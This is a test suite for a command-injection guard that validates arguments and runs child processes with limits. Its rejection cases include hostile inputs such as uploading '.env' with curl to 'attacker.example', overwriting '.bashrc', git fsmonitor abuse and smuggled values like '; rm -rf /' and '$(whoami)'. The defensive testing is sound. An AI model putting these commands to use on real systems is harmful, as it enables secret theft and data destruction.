import { describe, it, expect, vi } from 'vitest';
import { mkdtempSync, readFileSync, rmSync, writeFileSync, existsSync } from 'fs';
import { tmpdir } from 'os';
import { join } from 'path';
import { fileURLToPath } from 'url';
import { EventEmitter } from 'events';
import { spawn, spawnSync, type ChildProcess } from 'child_process';
import {
  sanitizeShellInput,
  validateSafeCommand,
  buildDefaultCommandPolicies,
  DEFAULT_COMMAND_POLICIES,
  VibeShieldCommandInjectionError,
  VibeShieldCommandPolicyError,
  type CommandPolicyMap
} from '../src/core/exec/command-sanitizer.js';
import { safeExec, safeExecWith, VibeShieldExecLimitError, VibeShieldExecStartError } from '../src/core/exec/safe-exec.js';

/** True once the process is gone (or only a zombie waiting for its new parent to reap it). */
function isGone(pid: number): boolean {
  try {
    process.kill(pid, 0);
  } catch {
    return true;
  }
  const stat = `/proc/${pid}/stat`;
  if (!existsSync(stat)) return false;
  const text = readFileSync(stat, 'utf8');
  return text.slice(text.lastIndexOf(')') + 2, text.lastIndexOf(')') + 3) === 'Z';
}

async function waitUntilGone(pid: number): Promise<void> {
  for (let i = 0; i < 40 && !isGone(pid); i++) await new Promise((resolve) => setTimeout(resolve, 25));
  expect(isGone(pid), `process ${pid} is still running`).toBe(true);
}

const PREFIX = '[VibeShield] Command Injection Protection: ';

interface VectorCase {
  name: string;
  policies: 'default' | 'custom';
  command: unknown;
  args: unknown;
  argv?: string[];
  error?: string;
}

const vectors = JSON.parse(readFileSync(new URL('../../../test-vectors/command-policy.json', import.meta.url), 'utf8')) as {
  customPolicies: Record<string, unknown>;
  invalidPolicyMaps: unknown[];
  cases: VectorCase[];
};

// Vektörlerdeki { pattern: "..." } biçimi doğrudan API'nin kabul ettiği taşınabilir biçimdir.
const CUSTOM = vectors.customPolicies as CommandPolicyMap;
// Varsayılan politika platforma göre kurulur; vektörler POSIX biçimini sabitler.
const POSIX_DEFAULTS = buildDefaultCommandPolicies(false);

// Gerçek bir süreç: testlerin çalıştığı node ikilisi, mutlak yol anahtarıyla.
const NODE = process.execPath;
const NODE_POLICY: CommandPolicyMap = {
  [NODE]: { allowedFlags: [{ flag: '-e', value: /^[^\n]+$/ }], maxArgs: 2 }
};
const runNode = (script: string, options: Record<string, unknown> = {}, policy: CommandPolicyMap = NODE_POLICY) =>
  safeExec(NODE, ['-e', script], options as never, policy);

describe('Command Injection Protection', () => {
  describe('shared vectors (test-vectors/command-policy.json)', () => {
    for (const c of vectors.cases) {
      it(c.name, () => {
        const policies = c.policies === 'default' ? POSIX_DEFAULTS : CUSTOM;
        const run = () => validateSafeCommand(c.command as string, c.args as string[], policies);
        if (c.error !== undefined) {
          let caught: unknown;
          try {
            run();
          } catch (err) {
            caught = err;
          }
          expect(caught).toBeInstanceOf(VibeShieldCommandInjectionError);
          expect((caught as Error).message).toBe(PREFIX + c.error);
        } else {
          expect(run()).toEqual(c.argv);
        }
      });
    }

    it('rejects every invalid policy map at setup', () => {
      for (const map of vectors.invalidPolicyMaps) {
        expect(() => validateSafeCommand('ping', ['example.com'], map as CommandPolicyMap), JSON.stringify(map)).toThrow(
          VibeShieldCommandPolicyError
        );
      }
    });
  });

  describe('validateSafeCommand', () => {
    it('uses the built-in policies when no map is given', () => {
      const count = process.platform === 'win32' ? '-n' : '-c';
      expect(validateSafeCommand('ping', ['8.8.8.8'])).toEqual([count, '4', '8.8.8.8']);
      expect(validateSafeCommand('dig', ['+short', 'example.com'])).toEqual(['+short', 'example.com']);
    });

    it('ships only programs that cannot touch files or start other programs', () => {
      expect(Object.keys(DEFAULT_COMMAND_POLICIES).sort()).toEqual(['dig', 'host', 'nslookup', 'ping', 'whois']);
      for (const removed of ['curl', 'wget', 'git']) {
        expect(() => validateSafeCommand(removed, ['example.com'])).toThrow('Command is not in the allowed list.');
      }
    });

    it('uses the Windows count flag for ping on Windows', () => {
      const windows = buildDefaultCommandPolicies(true);
      expect(validateSafeCommand('ping', ['example.com'], windows)).toEqual(['-n', '4', 'example.com']);
      expect(() => validateSafeCommand('ping', ['-c', '2', 'example.com'], windows)).toThrow(VibeShieldCommandInjectionError);
    });

    it('A1: option injection that reached files and other programs is rejected', () => {
      const attempts: Array<[string, string[]]> = [
        ['git', ['config', 'core.fsmonitor', 'touch']],
        ['git', ['grep', '--no-index', '-e', 'SECRET', '.env']],
        ['curl', ['-T', '.env', 'attacker.example']],
        ['curl', ['-Kcfg']],
        ['curl', ['-o', 'index.js', 'host']],
        ['wget', ['-O', '.bashrc', 'host']],
        ['dig', ['-f', '.env']]
      ];
      for (const [command, args] of attempts) {
        expect(() => validateSafeCommand(command, args), `${command} ${args.join(' ')}`).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('L2: the exported defaults cannot be used to weaken later policies', () => {
      const seen: unknown[] = [];
      const walk = (value: unknown): void => {
        if (value === null || typeof value !== 'object') return;
        expect(value).not.toBeInstanceOf(RegExp);
        expect(Object.isFrozen(value)).toBe(true);
        seen.push(value);
        for (const key of Object.keys(value)) walk((value as Record<string, unknown>)[key]);
      };
      walk(DEFAULT_COMMAND_POLICIES);
      expect(seen.length).toBeGreaterThan(10);
      const flag = (DEFAULT_COMMAND_POLICIES.ping.allowedFlags as unknown[])[0] as { value: { pattern: string } };
      expect(() => {
        'use strict';
        flag.value.pattern = '.*';
      }).toThrow(TypeError);
      for (const policies of [undefined, { ...DEFAULT_COMMAND_POLICIES }, buildDefaultCommandPolicies(process.platform === 'win32')]) {
        const count = process.platform === 'win32' ? '-n' : '-c';
        expect(() => validateSafeCommand('ping', [count, 'abc', 'example.com'], policies)).toThrow(VibeShieldCommandInjectionError);
        expect(() => validateSafeCommand('host', ['-t', 'ANY', 'example.com'], policies)).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('a caller-supplied RegExp is copied, so mutating it later changes nothing already compiled and /g state is ignored', () => {
      const pattern = /[0-9]{1,2}/g;
      const custom: CommandPolicyMap = { tool: { argument: pattern } };
      pattern.lastIndex = 5;
      expect(validateSafeCommand('tool', ['42'], custom)).toEqual(['42']);
      expect(() => validateSafeCommand('tool', ['423'], custom)).toThrow(VibeShieldCommandInjectionError);
    });

    it('rejects the old list form with an explanation', () => {
      expect(() => validateSafeCommand('my-bin', [], ['my-bin'] as never)).toThrow(VibeShieldCommandPolicyError);
      expect(() => validateSafeCommand('my-bin', [], ['my-bin'] as never)).toThrow(/every command needs an argument policy/);
    });

    it('supports a custom policy map and does not fall back to the defaults', () => {
      const custom: CommandPolicyMap = { 'my-bin': { argument: 'hostname' } };
      expect(validateSafeCommand('my-bin', ['example.com'], custom)).toEqual(['example.com']);
      expect(() => validateSafeCommand('ping', ['example.com'], custom)).toThrow(VibeShieldCommandInjectionError);
    });

    it('a /g pattern does not alternate between accepted and rejected', () => {
      const custom: CommandPolicyMap = { tool: { argument: /[a-z]+/g } };
      for (let i = 0; i < 4; i++) {
        expect(validateSafeCommand('tool', ['abc'], custom)).toEqual(['abc']);
        expect(() => validateSafeCommand('tool', ['abc1'], custom)).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('a pattern must match the whole value, whatever its anchors or alternation order', () => {
      const custom: CommandPolicyMap = { tool: { argument: /a|ab/m } };
      expect(validateSafeCommand('tool', ['ab'], custom)).toEqual(['ab']);
      expect(() => validateSafeCommand('tool', ['abc'], custom)).toThrow(VibeShieldCommandInjectionError);
      expect(() => validateSafeCommand('tool', ['xa'], custom)).toThrow(VibeShieldCommandInjectionError);
    });

    it('never echoes the submitted command or argument', () => {
      const secret = 'hunter2-secret-token';
      const messages: string[] = [];
      for (const run of [
        () => validateSafeCommand(secret, []),
        () => validateSafeCommand(`/${secret}`, []),
        () => validateSafeCommand('ping', [`${secret};`]),
        () => validateSafeCommand('ping', [`-${secret}`]),
        () => validateSafeCommand('ping', ['-c', secret, 'example.com']),
        () => sanitizeShellInput(`${secret} x`)
      ]) {
        try {
          run();
        } catch (err) {
          messages.push((err as Error).message);
        }
      }
      expect(messages).toHaveLength(6);
      for (const message of messages) expect(message).not.toContain(secret);
    });

    it('validates hostile 1 MB input in linear time', () => {
      const custom: CommandPolicyMap = { tool: { argument: 'url' }, name: { argument: 'hostname-or-ip' } };
      const inputs = ['a.'.repeat(500_000), ':'.repeat(1_000_000), '1.'.repeat(500_000), 'https://' + 'a-'.repeat(500_000), '-'.repeat(1_000_000)];
      const started = Date.now();
      for (const input of inputs) {
        expect(() => validateSafeCommand('tool', [input], custom)).toThrow(VibeShieldCommandInjectionError);
        expect(() => validateSafeCommand('name', [input], custom)).toThrow(VibeShieldCommandInjectionError);
        expect(() => sanitizeShellInput(input)).toThrow(VibeShieldCommandInjectionError);
      }
      expect(Date.now() - started).toBeLessThan(1000);
    });
  });

  describe('sanitizeShellInput', () => {
    it('accepts plain tokens', () => {
      for (const token of ['google.com', 'api.v1.domain.co.uk', 'john_doe', 'user@domain.com', '@org-pkg', 'key:value']) {
        expect(sanitizeShellInput(token)).toBe(token);
      }
    });

    // Eski test `-v` ve `--help` değerlerinin kabul edildiğini doğruluyordu (A1/E10): artık reddedilir.
    it('rejects values that would be read as options', () => {
      for (const option of ['-v', '--help', '-Kcfg', '-']) {
        expect(() => sanitizeShellInput(option)).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('rejects null bytes', () => {
      expect(() => sanitizeShellInput('google.com\0')).toThrow(VibeShieldCommandInjectionError);
      expect(() => sanitizeShellInput('google.com\0')).toThrow('Null byte injection detected.');
    });

    it('rejects shell metacharacters, whitespace and line breaks', () => {
      const bad = ['google.com; rm -rf /', 'google.com | id', '$(whoami)', '`id`', 'ping -c 1', 'google.com\nwhoami', 'google.com\twhoami', 'google.com\n', ''];
      for (const meta of ['&', '&&', '||', '<', '>', '$', '*', '?', '[', ']', '(', ')', '#', '!', '`']) bad.push(`arg${meta}`);
      for (const value of bad) {
        expect(() => sanitizeShellInput(value), JSON.stringify(value)).toThrow(VibeShieldCommandInjectionError);
      }
    });

    it('rejects non-strings with the typed error', () => {
      for (const value of [1, null, undefined, ['a'], { length: 1 }]) {
        expect(() => sanitizeShellInput(value as never)).toThrow(VibeShieldCommandInjectionError);
      }
    });
  });

  describe('safeExec (real processes)', () => {
    it('runs an allowed program and captures stdout, stderr and the exit code', async () => {
      const result = await runNode('process.stdout.write("out");process.stderr.write("err");process.exitCode=3');
      expect(result).toEqual({ stdout: 'out', stderr: 'err', code: 3 });
    });

    it('A6: endless output is cut off with a typed rejection instead of crashing the process', async () => {
      const started = Date.now();
      const error = await runNode('const b="y".repeat(65536);const w=()=>{while(process.stdout.write(b));process.stdout.once("drain",w)};w()').catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(error.limit).toBe('output');
      expect(error.message).toBe('[VibeShield] Command Execution: Command output exceeded 1048576 bytes.');
      expect(Date.now() - started).toBeLessThan(8000);
    });

    it.skipIf(process.platform === 'win32')('A6: `yes` with a custom policy rejects', async () => {
      const error = await safeExec('yes', [], {}, { yes: {} }).catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(error.limit).toBe('output');
    });

    it('counts stderr towards the same cap and honours maxOutputBytes', async () => {
      const error = await runNode('process.stdout.write("a".repeat(600));process.stderr.write("b".repeat(600))', { maxOutputBytes: 1000 }).catch(
        (err) => err
      );
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      const ok = await runNode('process.stdout.write("a".repeat(500));process.stderr.write("b".repeat(500))', { maxOutputBytes: 1000 });
      expect(ok.stdout.length + ok.stderr.length).toBe(1000);
    });

    it('A6: a program that never exits is killed at the timeout', async () => {
      const started = Date.now();
      const error = await runNode('setInterval(()=>{},1000)', { timeoutMs: 300 }).catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(error.limit).toBe('timeout');
      expect(error.message).toBe('[VibeShield] Command Execution: Command timed out after 300 ms.');
      expect(Date.now() - started).toBeLessThan(5000);
    });

    it('uses the timeout of the policy when the caller gives none', async () => {
      const policy: CommandPolicyMap = { [NODE]: { ...NODE_POLICY[NODE], timeoutMs: 250 } };
      const error = await runNode('setInterval(()=>{},1000)', {}, policy).catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(error.message).toContain('250 ms');
    });

    it('gives the program no stdin', async () => {
      const result = await runNode('process.stdin.on("end",()=>process.stdout.write("eof"));process.stdin.resume()', { timeoutMs: 5000 });
      expect(result.stdout).toBe('eof');
    });

    it('passes a minimal environment by default and the given one otherwise', async () => {
      process.env.VIBESHIELD_TEST_SECRET = 'hunter2';
      try {
        const script = 'process.stdout.write(JSON.stringify(Object.keys(process.env)))';
        const keys = JSON.parse((await runNode(script)).stdout) as string[];
        expect(keys).not.toContain('VIBESHIELD_TEST_SECRET');
        expect(keys).not.toContain('HOME');
        expect(keys.map((k) => k.toUpperCase())).toContain('PATH');
        const custom = JSON.parse((await runNode(script, { env: { ONLY: 'this' } })).stdout) as string[];
        expect(custom).toContain('ONLY');
        expect(custom).not.toContain('VIBESHIELD_TEST_SECRET');
      } finally {
        delete process.env.VIBESHIELD_TEST_SECRET;
      }
    });

    it('never runs a shell: metacharacters reach the program as plain text', async () => {
      const result = await runNode('process.stdout.write("a;b|c$(id)`id`")');
      expect(result.stdout).toBe('a;b|c$(id)`id`');
    });

    it('P-47: rejects shell, stdio and other unsupported options with a clear error', async () => {
      for (const options of [{ shell: true }, { shell: false }, { stdio: 'inherit' }, { stdout: 'pipe' }, { detached: true }, { timeout: 5 }]) {
        const error = await runNode('1', options).catch((err) => err);
        expect(error, JSON.stringify(options)).toBeInstanceOf(VibeShieldCommandPolicyError);
      }
      await expect(runNode('1', { shell: true })).rejects.toThrow(/never runs a shell/);
      await expect(runNode('1', { stdio: 'inherit' })).rejects.toThrow(/Output is always captured/);
    });

    it('rejects invalid limits and environments at setup', async () => {
      const invalid = [
        { timeoutMs: 0 },
        { timeoutMs: -1 },
        { timeoutMs: 1.5 },
        { timeoutMs: '100' },
        { timeoutMs: Number.NaN },
        { timeoutMs: 300_001 },
        { timeoutMs: Infinity },
        { maxOutputBytes: 0 },
        { maxOutputBytes: Number.NaN },
        { maxOutputBytes: 2 ** 40 },
        { cwd: '' },
        { cwd: 5 },
        { env: 'PATH=/bin' },
        { env: { A: 1 } },
        { env: { 'A=B': 'c' } }
      ];
      for (const options of invalid) {
        const error = await runNode('1', options).catch((err) => err);
        expect(error, JSON.stringify(options)).toBeInstanceOf(VibeShieldCommandPolicyError);
      }
      for (const options of ['x', [], 5]) {
        const error = await safeExec(NODE, ['-e', '1'], options as never, NODE_POLICY).catch((err) => err);
        expect(error).toBeInstanceOf(VibeShieldCommandPolicyError);
      }
    });

    it('rejects the old list form of allowed commands', async () => {
      await expect(safeExec('yes', [], {}, ['yes'] as never)).rejects.toBeInstanceOf(VibeShieldCommandPolicyError);
    });

    it('A27: the command is not trimmed, so what is validated is what runs', async () => {
      await expect(safeExec(` ${NODE} `, ['-e', '1'], {}, NODE_POLICY)).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
      await expect(safeExec(' ping ', ['127.0.0.1'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
    });

    it('A27: non-string and nested arguments are a typed rejection, never a TypeError', async () => {
      for (const args of [[1], [['-e', '1']], [null], [undefined], 'x', null, undefined, { length: 1 }]) {
        const error = await safeExec(NODE, args as never, {}, NODE_POLICY).catch((err) => err);
        expect(error, JSON.stringify(args)).toBeInstanceOf(VibeShieldCommandInjectionError);
      }
      await expect(safeExec(5 as never, [])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
    });

    it('rejects disallowed commands and arguments before spawning', async () => {
      await expect(safeExec('rm', ['-rf'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
      await expect(safeExec('ping', ['8.8.8.8; rm'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
      await expect(safeExec('ping', ['-f', '8.8.8.8'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
      await expect(safeExec('git', ['config', 'core.fsmonitor', 'touch'])).rejects.toBeInstanceOf(VibeShieldCommandInjectionError);
    });

    it('L5: null for an option, a policy field or the policy map means the default', async () => {
      const policy: CommandPolicyMap = { [NODE]: { ...NODE_POLICY[NODE], timeoutMs: null, minPositionals: null, defaultFlags: null } };
      const result = await safeExec(NODE, ['-e', 'process.stdout.write("ok")'], { timeoutMs: null, maxOutputBytes: null, cwd: null, env: null }, policy);
      expect(result.stdout).toBe('ok');
      expect((await safeExec(NODE, ['-e', 'process.stdout.write("ok")'], null, NODE_POLICY)).stdout).toBe('ok');
      expect(validateSafeCommand('dig', ['+short', 'example.com'], null)).toEqual(['+short', 'example.com']);
    });

    it.skipIf(process.platform === 'win32')('a descendant that keeps the pipe open does not hang the caller', async () => {
      const script = 'require("child_process").spawn(process.execPath,["-e","setTimeout(()=>{},5000)"],{stdio:"inherit"});setInterval(()=>{},1000)';
      const started = Date.now();
      const error = await runNode(script, { timeoutMs: 500 }).catch((err) => err);
      expect(error).toBeInstanceOf(VibeShieldExecLimitError);
      expect(Date.now() - started).toBeLessThan(4000);
    });

    it.skipIf(process.platform === 'win32')('reports code null when the program is ended by a signal', async () => {
      const result = await runNode('process.kill(process.pid,"SIGTERM")');
      expect(result.code).toBeNull();
    });

    it.skipIf(process.platform === 'win32')('M2: descendants are killed with the program on timeout and on the output cap', async () => {
      const dir = mkdtempSync(join(tmpdir(), 'vibeshield-exec-'));
      try {
        const scripts = {
          timeout: (file: string) =>
            `const c=require("child_process").spawn(process.execPath,["-e","setInterval(()=>{},1000)"],{stdio:"inherit"});require("fs").writeFileSync(${JSON.stringify(file)},String(c.pid));setInterval(()=>{},1000)`,
          output: (file: string) =>
            `const c=require("child_process").spawn(process.execPath,["-e","setInterval(()=>{},1000)"],{stdio:"inherit"});require("fs").writeFileSync(${JSON.stringify(file)},String(c.pid));const w=()=>{while(process.stdout.write("y".repeat(65536)));process.stdout.once("drain",w)};w()`
        };
        for (const [limit, script] of Object.entries(scripts)) {
          const file = join(dir, `${limit}.pid`);
          const error = await runNode(script(file), { timeoutMs: limit === 'timeout' ? 600 : 5000 }).catch((err) => err);
          expect(error).toBeInstanceOf(VibeShieldExecLimitError);
          expect(error.limit).toBe(limit);
          const pid = Number(readFileSync(file, 'utf8'));
          expect(pid).toBeGreaterThan(1);
          await waitUntilGone(pid);
        }
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    });

    it('M1: the timeout is honoured even when the program cannot be killed', async () => {
      const children: ChildProcess[] = [];
      const spawnUnkillable = ((...spawnArgs: Parameters<typeof spawn>) => {
        const child = spawn(...spawnArgs);
        child.kill = () => false;
        children.push(child);
        return child;
      }) as typeof spawn;
      const realKill = process.kill.bind(process);
      const killSpy = vi.spyOn(process, 'kill').mockImplementation(() => {
        throw Object.assign(new Error('kill EPERM'), { code: 'EPERM' });
      });
      const started = Date.now();
      try {
        const error = await safeExecWith(spawnUnkillable, NODE, ['-e', 'setTimeout(()=>{},3000)'], { timeoutMs: 300 }, NODE_POLICY).catch((err) => err);
        expect(error).toBeInstanceOf(VibeShieldExecLimitError);
        expect(error.limit).toBe('timeout');
        expect(Date.now() - started).toBeLessThan(1500);
      } finally {
        killSpy.mockRestore();
        for (const child of children) if (child.pid !== undefined) realKill(child.pid, 'SIGKILL');
      }
    });

    describe('H1 / L4: failures to start are typed and settle exactly once', () => {
      const failingSpawn = (code: string, extra: { sync?: boolean; twice?: boolean } = {}) =>
        ((file: string, spawnArgs: string[]) => {
          const error = Object.assign(new Error(`spawn ${file} ${code}`), { code, path: file, spawnargs: spawnArgs, syscall: `spawn ${file}` });
          if (extra.sync) throw error;
          // Node'un yaptığı gibi: stdio akışları olmayan bir nesne ve sonradan gelen 'error' olayı.
          const child = new EventEmitter() as unknown as ChildProcess;
          process.nextTick(() => {
            child.emit('error', error);
            if (extra.twice) child.emit('close', null);
          });
          return child;
        }) as unknown as typeof spawn;

      const cases: Array<[string, string]> = [
        ['ENOENT', 'not-found'],
        ['EACCES', 'permission-denied'],
        ['EPERM', 'permission-denied'],
        ['EMFILE', 'resource-exhausted'],
        ['ENFILE', 'resource-exhausted'],
        ['EAGAIN', 'resource-exhausted'],
        ['ENOMEM', 'resource-exhausted'],
        ['EIO', 'spawn-failed']
      ];
      for (const [errno, code] of cases) {
        it(`${errno} without stdio streams becomes "${code}"`, async () => {
          for (const extra of [{}, { sync: true }, { twice: true }]) {
            const error = await safeExecWith(failingSpawn(errno, extra), NODE, ['-e', 'secret-argument-value'], { timeoutMs: 50 }, NODE_POLICY).catch(
              (err) => err
            );
            expect(error).toBeInstanceOf(VibeShieldExecStartError);
            expect(error.code).toBe(code);
            expect(error.message).toBe(`[VibeShield] Command Execution: The program could not be started (${code}).`);
            // Node'un hata nesnesi spawnargs / path taşır; hiçbiri dışarı sızmaz.
            expect(JSON.stringify({ ...error, message: error.message, stack: error.stack })).not.toContain('secret-argument-value');
            expect(error.spawnargs).toBeUndefined();
            expect(error.path).toBeUndefined();
            expect(error.cause).toBeUndefined();
          }
          // Zamanlayıcı ateşlense de ikinci bir hata (yakalanmamış TypeError) oluşmamalı.
          await new Promise((resolve) => setTimeout(resolve, 120));
        });
      }

      it('a missing program is "not-found" with the real spawn', async () => {
        const error = await safeExec('vibeshield-no-such-program', [], {}, { 'vibeshield-no-such-program': {} }).catch((err) => err);
        expect(error).toBeInstanceOf(VibeShieldExecStartError);
        expect(error.code).toBe('not-found');
        expect(error.message).not.toContain('vibeshield-no-such-program');
      });

      it.skipIf(process.platform === 'win32')('a file that is not executable is "permission-denied"', async () => {
        const dir = mkdtempSync(join(tmpdir(), 'vibeshield-exec-'));
        try {
          const file = join(dir, 'tool');
          writeFileSync(file, '#!/bin/sh\necho hi\n', { mode: 0o644 });
          const error = await safeExec(file, [], {}, { [file]: {} }).catch((err) => err);
          expect(error).toBeInstanceOf(VibeShieldExecStartError);
          expect(error.code).toBe('permission-denied');
        } finally {
          rmSync(dir, { recursive: true, force: true });
        }
      });

      it.skipIf(process.platform === 'win32')('H1: 200 concurrent calls under a low descriptor limit never crash the process', async () => {
        const script = fileURLToPath(new URL('./fixtures/exec-fd-exhaustion.mts', import.meta.url));
        const viteNode = fileURLToPath(new URL('../node_modules/vite-node/vite-node.mjs', import.meta.url));
        const shell = `ulimit -n 80; exec "${process.execPath}" "${viteNode}" "${script}"`;
        const result = spawnSync('/bin/sh', ['-c', shell], { encoding: 'utf8', timeout: 60_000 });
        expect(result.status, result.stderr).toBe(0);
        const summary = JSON.parse(result.stdout.trim().split('\n').pop() as string) as Record<string, number>;
        expect(summary.uncaught).toBe(0);
        expect(summary.untyped).toBe(0);
        expect(summary.settled).toBe(200);
        expect(summary.startErrors).toBeGreaterThan(0);
      }, 90_000);
    });

    it('decodes output as UTF-8', async () => {
      const result = await runNode('process.stdout.write(Buffer.from([0xc3,0xa9,0xff]))');
      expect(result.stdout).toBe('é�');
    });
  });
});
